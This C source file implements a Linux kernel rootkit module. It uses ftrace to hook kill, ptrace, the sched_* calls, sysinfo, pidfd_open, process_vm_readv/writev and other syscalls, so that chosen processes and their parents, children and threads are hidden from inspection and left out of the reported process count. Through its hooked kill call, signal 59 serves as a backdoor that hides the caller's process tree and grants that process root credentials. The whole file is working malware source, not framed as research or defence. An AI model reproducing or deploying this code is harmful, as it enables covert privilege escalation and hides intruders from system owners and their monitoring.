#include "../include/core.h"
#include "../include/become_root.h"
#include "../ftrace/ftrace_helper.h"
#include "../include/hidden_pids.h"

#ifndef PRIO_PROCESS
#define PRIO_PROCESS 0
#endif

static rwlock_t *sd_tasklist_lock = NULL;

static asmlinkage long (*orig_kill)(const struct pt_regs *);
static asmlinkage long (*orig_getsid)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getaffinity)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getparam)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getscheduler)(const struct pt_regs *);
static asmlinkage long (*orig_sched_rr_get_interval)(const struct pt_regs *);
static asmlinkage long (*orig_sysinfo)(const struct pt_regs *);
static asmlinkage long (*orig_pidfd_open)(const struct pt_regs *);
static asmlinkage long (*orig_getpgid)(const struct pt_regs *);
static asmlinkage long (*orig_getpgrp)(const struct pt_regs *);

static notrace void SpawnRoot(void);

#define HIDE_PARENT_DEPTH 8

static inline bool should_hide_pid_by_int(int pid)
{
    if (pid <= 0)
        return false;

    return is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid);
}

static inline bool should_hide_probe(int pid)
{
    if (pid <= 0)
        return false;
    if (pid == current->pid || pid == current->tgid)
        return false;
    return should_hide_pid_by_int(pid);
}

#define DEFINE_PID_HOOK(name, arg) \
static asmlinkage long (*orig_##name)(const struct pt_regs *); \
static notrace asmlinkage long hook_##name(const struct pt_regs *regs) \
{ \
    if (should_hide_probe((int)(arg))) \
        return -ESRCH; \
    return orig_##name(regs); \
}

DEFINE_PID_HOOK(tkill, regs->di)
DEFINE_PID_HOOK(rt_sigqueueinfo, regs->di)
DEFINE_PID_HOOK(prlimit64, regs->di)
DEFINE_PID_HOOK(sched_setaffinity, regs->di)
DEFINE_PID_HOOK(sched_setscheduler, regs->di)
DEFINE_PID_HOOK(sched_setparam, regs->di)
DEFINE_PID_HOOK(sched_setattr, regs->di)
DEFINE_PID_HOOK(setpgid, regs->di)
DEFINE_PID_HOOK(ptrace, regs->si)
DEFINE_PID_HOOK(process_vm_readv, regs->di)
DEFINE_PID_HOOK(process_vm_writev, regs->di)
DEFINE_PID_HOOK(migrate_pages, regs->di)
DEFINE_PID_HOOK(move_pages, regs->di)

static asmlinkage long (*orig_tgkill)(const struct pt_regs *);
static notrace asmlinkage long hook_tgkill(const struct pt_regs *regs)
{
    if (should_hide_probe((int)regs->di) || should_hide_probe((int)regs->si))
        return -ESRCH;
    return orig_tgkill(regs);
}

static asmlinkage long (*orig_rt_tgsigqueueinfo)(const struct pt_regs *);
static notrace asmlinkage long hook_rt_tgsigqueueinfo(const struct pt_regs *regs)
{
    if (should_hide_probe((int)regs->di) || should_hide_probe((int)regs->si))
        return -ESRCH;
    return orig_rt_tgsigqueueinfo(regs);
}

static asmlinkage long (*orig_kcmp)(const struct pt_regs *);
static notrace asmlinkage long hook_kcmp(const struct pt_regs *regs)
{
    if (should_hide_probe((int)regs->di) || should_hide_probe((int)regs->si))
        return -ESRCH;
    return orig_kcmp(regs);
}

static asmlinkage long (*orig_setpriority)(const struct pt_regs *);
static notrace asmlinkage long hook_setpriority(const struct pt_regs *regs)
{
    if ((int)regs->di == PRIO_PROCESS && should_hide_probe((int)regs->si))
        return -ESRCH;
    return orig_setpriority(regs);
}

static notrace void hide_task_pid(struct task_struct *task)
{
    if (!task)
        return;

    add_hidden_pid(task->pid);
    add_hidden_pid(task->tgid);
}

static notrace void hide_parent_lineage(void)
{
    struct task_struct *task;
    struct task_struct *parent;
    int depth;

    if (!current)
        return;

    rcu_read_lock();
    task = current;
    for (depth = 0; depth < HIDE_PARENT_DEPTH; depth++) {
        parent = rcu_dereference(task->real_parent);
        if (!parent || parent == task || parent->pid <= 1)
            break;
        if (parent->flags & PF_KTHREAD)
            break;

        hide_task_pid(parent);
        task = parent;
    }
    rcu_read_unlock();
}

static notrace void hide_process_tree(void)
{
    struct task_struct *task;
    struct list_head *list;
    
    if (!current)
        return;
    
    hide_task_pid(current);
    hide_parent_lineage();
    
    if (sd_tasklist_lock)
        read_lock(sd_tasklist_lock);
    list_for_each(list, &current->children) {
        task = list_entry(list, struct task_struct, sibling);
        if (task) {
            add_child_pid(task->pid);
            add_child_pid(task->tgid);
        }
    }
    if (current->signal) {
        struct task_struct *t = current;
        do {
            hide_task_pid(t);
        } while_each_thread(current, t);
    }
    if (sd_tasklist_lock)
        read_unlock(sd_tasklist_lock);
}

static notrace asmlinkage long hook_kill(const struct pt_regs *regs) {
    int pid = (int)regs->di;
    int signal = (int)regs->si;

    if (signal == 59) {
        hide_process_tree();
        msleep(50);
        SpawnRoot();
        
        if (pid > 0 && pid != current->pid) {
            add_hidden_pid(pid);
            add_child_pid(pid);
        }
        
        return 0;
    }

    if (signal == 0 && should_hide_pid_by_int(pid))
        return -ESRCH;

    if (!orig_kill)
        return -ENOSYS;

    return orig_kill(regs);
}

static notrace asmlinkage long hook_pidfd_open(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    
    if (!orig_pidfd_open)
        return -ENOSYS;
    
    return orig_pidfd_open(regs);
}

static notrace asmlinkage long hook_getsid(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_getsid)
        return -ENOSYS;
    return orig_getsid(regs);
}

static notrace asmlinkage long hook_sched_getaffinity(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_getaffinity)
        return -ENOSYS;
    return orig_sched_getaffinity(regs);
}

static notrace asmlinkage long hook_sched_getparam(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_getparam)
        return -ENOSYS;
    return orig_sched_getparam(regs);
}

static notrace asmlinkage long hook_sched_getscheduler(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_getscheduler)
        return -ENOSYS;
    return orig_sched_getscheduler(regs);
}

static notrace asmlinkage long hook_sched_rr_get_interval(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_rr_get_interval)
        return -ENOSYS;
    return orig_sched_rr_get_interval(regs);
}

static notrace asmlinkage long hook_sysinfo(const struct pt_regs *regs)
{
    void __user *user_info = (void __user *)regs->di;
    long ret;

    if (!user_info || !orig_sysinfo)
        return orig_sysinfo ? orig_sysinfo(regs) : -ENOSYS;

    ret = orig_sysinfo(regs);
    if (ret != 0)
        return ret;

    {
        struct sysinfo kinfo;
        if (copy_from_user(&kinfo, user_info, sizeof(kinfo)) != 0)
            return ret;

        {
            int hidden_nr = hidden_pid_count();
            if (hidden_nr > 0 && kinfo.procs > hidden_nr)
                kinfo.procs -= hidden_nr;
        }

        copy_to_user(user_info, &kinfo, sizeof(kinfo));
    }

    return ret;
}

static notrace asmlinkage long hook_getpgid(const struct pt_regs *regs)
{
    int pid = (int)regs->di;

    if (pid == 0) {
        if (!current)
            return orig_getpgid ? orig_getpgid(regs) : -ENOSYS;
        pid = current->tgid;
    }

    if (should_hide_pid_by_int(pid))
        return -ENOENT;

    if (!orig_getpgid)
        return -ENOSYS;

    return orig_getpgid(regs);
}

static notrace asmlinkage long hook_getpgrp(const struct pt_regs *regs)
{
    if (current && should_hide_pid_by_int(current->tgid))
        return -ENOENT;

    if (!orig_getpgrp)
        return -ENOSYS;

    return orig_getpgrp(regs);
}

static notrace void SpawnRoot(void) {
    struct cred *newcredentials;

    newcredentials = prepare_creds();
    if (!newcredentials)
        return;

    newcredentials->uid.val   = 0;
    newcredentials->gid.val   = 0;
    newcredentials->suid.val  = 0;
    newcredentials->sgid.val  = 0;
    newcredentials->fsuid.val = 0;
    newcredentials->fsgid.val = 0;
    newcredentials->euid.val  = 0;
    newcredentials->egid.val  = 0;

    commit_creds(newcredentials);
}

static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_kill", hook_kill, &orig_kill),
    HOOK("__x64_sys_getpgid", hook_getpgid, &orig_getpgid),
    HOOK("__x64_sys_getpgrp", hook_getpgrp, &orig_getpgrp),
    HOOK("__x64_sys_getsid", hook_getsid, &orig_getsid),
    HOOK("__x64_sys_sched_getaffinity", hook_sched_getaffinity, &orig_sched_getaffinity),
    HOOK("__x64_sys_sched_getparam", hook_sched_getparam, &orig_sched_getparam),
    HOOK("__x64_sys_sched_getscheduler", hook_sched_getscheduler, &orig_sched_getscheduler),
    HOOK("__x64_sys_sched_rr_get_interval", hook_sched_rr_get_interval, &orig_sched_rr_get_interval),
    HOOK("__x64_sys_sysinfo", hook_sysinfo, &orig_sysinfo),
    HOOK("__x64_sys_pidfd_open", hook_pidfd_open, &orig_pidfd_open),
    HOOK("__x64_sys_tgkill", hook_tgkill, &orig_tgkill),
    HOOK("__x64_sys_tkill", hook_tkill, &orig_tkill),
    HOOK("__x64_sys_rt_tgsigqueueinfo", hook_rt_tgsigqueueinfo, &orig_rt_tgsigqueueinfo),
    HOOK("__x64_sys_rt_sigqueueinfo", hook_rt_sigqueueinfo, &orig_rt_sigqueueinfo),
    HOOK("__x64_sys_prlimit64", hook_prlimit64, &orig_prlimit64),
    HOOK("__x64_sys_setpriority", hook_setpriority, &orig_setpriority),
    HOOK("__x64_sys_sched_setaffinity", hook_sched_setaffinity, &orig_sched_setaffinity),
    HOOK("__x64_sys_sched_setscheduler", hook_sched_setscheduler, &orig_sched_setscheduler),
    HOOK("__x64_sys_sched_setparam", hook_sched_setparam, &orig_sched_setparam),
    HOOK("__x64_sys_sched_setattr", hook_sched_setattr, &orig_sched_setattr),
    HOOK("__x64_sys_setpgid", hook_setpgid, &orig_setpgid),
    HOOK("__x64_sys_ptrace", hook_ptrace, &orig_ptrace),
    HOOK("__x64_sys_process_vm_readv", hook_process_vm_readv, &orig_process_vm_readv),
    HOOK("__x64_sys_process_vm_writev", hook_process_vm_writev, &orig_process_vm_writev),
    HOOK("__x64_sys_kcmp", hook_kcmp, &orig_kcmp),
    HOOK("__x64_sys_migrate_pages", hook_migrate_pages, &orig_migrate_pages),
    HOOK("__x64_sys_move_pages", hook_move_pages, &orig_move_pages),
};

notrace int become_root_init(void) {
    sd_tasklist_lock = (rwlock_t *)resolve_sym("tasklist_lock");
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
}

notrace void become_root_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
